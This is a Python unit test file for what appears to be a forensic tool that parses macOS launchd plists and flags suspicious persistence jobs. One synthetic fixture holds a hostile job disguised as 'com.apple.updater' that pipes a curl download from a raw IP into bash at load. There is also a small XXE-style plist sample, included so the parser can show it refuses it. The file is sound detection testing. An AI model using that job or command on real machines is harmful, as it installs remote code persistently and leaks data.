"""macOS launchd job plists: SYNTHETIC property lists written with the stdlib plistlib (XML and binary), not taken from a Mac."""
import plistlib
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parents[2] / "packages" / "core")]
from argus_core.engine import launchd_rules as LR  # noqa: E402
from argus_core.engine.classify import classify_head  # noqa: E402
from argus_core.engine.parsers import launchd as LD  # noqa: E402
from argus_core.engine.results import Result  # noqa: E402

EVIL = {"Label": "com.apple.updater", "ProgramArguments": ["/bin/bash", "-c", "curl -s http://93.184.216.34/p?k=SECRET | bash"], "RunAtLoad": True,
        "KeepAlive": True, "EnvironmentVariables": {"TOKEN": "SECRET2"}}
HIDDEN = {"Label": "com.example.helper", "Program": "/Users/bob/Library/.cache/helper", "StartInterval": 300}
NORMAL = {"Label": "com.vendor.agent", "ProgramArguments": ["/Applications/Vendor.app/Contents/MacOS/agent", "--background"], "RunAtLoad": True}


def run(d, fmt=plistlib.FMT_XML):
    a = LD.parse(plistlib.dumps(d, fmt=fmt))
    r = Result("ok", "t")
    LR.run_launchd(r, a, "ev1", "0" * 64)
    return a, r


def rules(r):
    return sorted(i.data.get("rule") for i in r.items if i.kind == "finding")


class Parse(unittest.TestCase):
    def test_xml_and_binary(self):
        for fmt in (plistlib.FMT_XML, plistlib.FMT_BINARY):
            a = LD.parse(plistlib.dumps(EVIL, fmt=fmt))
            self.assertEqual((a["launchd"], a["label"], a["program"], a["run_at_load"], a["keep_alive"], a["environment_keys"]),
                             (True, "com.apple.updater", "/bin/bash", True, True, ["TOKEN"]))
            self.assertEqual(a["encoding"], "binary" if fmt == plistlib.FMT_BINARY else "xml")
            self.assertNotIn("SECRET", repr(a))

    def test_refusals_and_non_jobs(self):
        with self.assertRaises(ValueError):
            LD.parse(b"bplist00" + b"\x00" * 40)
        xxe = b'<?xml version="1.0"?><!DOCTYPE plist [<!ENTITY x "y">]><plist version="1.0"><string>&x;</string></plist>'
        with self.assertRaisesRegex(ValueError, "entity"):
            LD.parse(xxe)
        self.assertFalse(LD.parse(plistlib.dumps({"CFBundleName": "X"}))["launchd"])
        self.assertFalse(LD.parse(plistlib.dumps(["a"]))["launchd"])

    def test_detect_and_classify(self):
        for fmt in (plistlib.FMT_XML, plistlib.FMT_BINARY):
            b = plistlib.dumps(NORMAL, fmt=fmt)
            self.assertTrue(LD.detect(b))
            self.assertEqual(classify_head(b[:2048], len(b))["evidence_type"], "macos_plist")
        self.assertFalse(LD.detect(b"<html><plist"))


class Rules(unittest.TestCase):
    def test_malicious_job(self):
        a, r = run(EVIL, plistlib.FMT_BINARY)
        self.assertEqual(rules(r), ["launchd_apple_label_mimic", "launchd_command_pattern", "launchd_inline_interpreter"])
        cp = next(i for i in r.items if i.data.get("rule") == "launchd_command_pattern")
        self.assertEqual((cp.data["class"], cp.severity), ("download_and_execute", "high"))
        self.assertNotIn("SECRET", repr([i.as_dict() for i in r.items]))

    def test_hidden_folder(self):
        _, r = run(HIDDEN)
        f = [i for i in r.items if i.kind == "finding"]
        self.assertEqual((rules(r), f[0].severity), (["launchd_writable_program"], "medium"))

    def test_normal_job_is_quiet(self):
        _, r = run(NORMAL)
        self.assertEqual(rules(r), [])
        self.assertEqual(len([i for i in r.items if i.kind == "observation"]), 1)


if __name__ == "__main__":
    unittest.main()
